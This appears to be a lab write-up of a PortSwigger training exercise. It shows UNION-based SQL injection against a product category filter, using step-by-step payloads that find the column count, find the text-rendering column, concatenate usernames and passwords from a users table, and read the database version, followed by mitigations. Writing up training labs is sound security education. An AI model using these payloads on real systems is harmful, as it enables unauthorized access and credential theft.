# SQL Injection UNION Attack — Retrieving Multiple Values in a Single Column

**Lab:** [PortSwigger — SQL injection UNION attack, retrieving multiple values in a single column](https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column)
**Difficulty:** Practitioner
**Category:** SQL Injection — UNION-based

## Vulnerability

The application's product category filter passes user input directly into a SQL query without sanitization. Because the response from the database is reflected back into the page, an attacker can use a `UNION SELECT` statement to pull data from other tables (such as a `users` table) and have it displayed alongside the normal product results.

## Goal

Retrieve all usernames and passwords from the `users` table and log in as the administrator.

## Steps

**1. Determine the number of columns the query uses.**

Used `ORDER BY` on the injectable parameter and increased the column number until the server returned an error:

```
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--   → Internal Server Error
```

This confirms the query selects **2 columns**.

**2. Determine which columns accept string data.**

```
' UNION SELECT 'a', NULL--   → Internal Server Error
' UNION SELECT NULL, 'b'--   → accepted, displayed on page
```

Only the second column accepts string output. The first column must be a different data type (e.g. numeric), so `NULL` is used as a placeholder there.

**3. Extract data from the `users` table.**

```
' UNION SELECT NULL, username FROM users--
' UNION SELECT NULL, password FROM users--
```

Since only one column displays text, both username and password can be combined into that single column using string concatenation:

```
' UNION SELECT NULL, username || password FROM users--
```

This returns every username immediately followed by its password in the one visible output column.

**4. (Optional) Fingerprint the database.**

```
' UNION SELECT NULL, version()--
```

Not required to solve the lab, but useful for confirming the back-end (PostgreSQL in this case) and tailoring further queries.

## Result

The concatenated output revealed the administrator's username and password, which were then used to log in successfully.

## Key takeaway

A UNION attack only works when the attacker knows (or can discover) the exact number of columns in the original query and which of those columns are rendered as text in the response. When the number of visible "slots" is smaller than the number of values needed, concatenation lets you smuggle multiple values through a single column.

## Mitigation

- Use parameterized queries / prepared statements instead of concatenating user input into SQL.
- Apply the principle of least privilege to the database account used by the application, so even a successful injection cannot read tables like `users`.
- Validate and whitelist input for fields like category filters (e.g. only allow known category IDs).
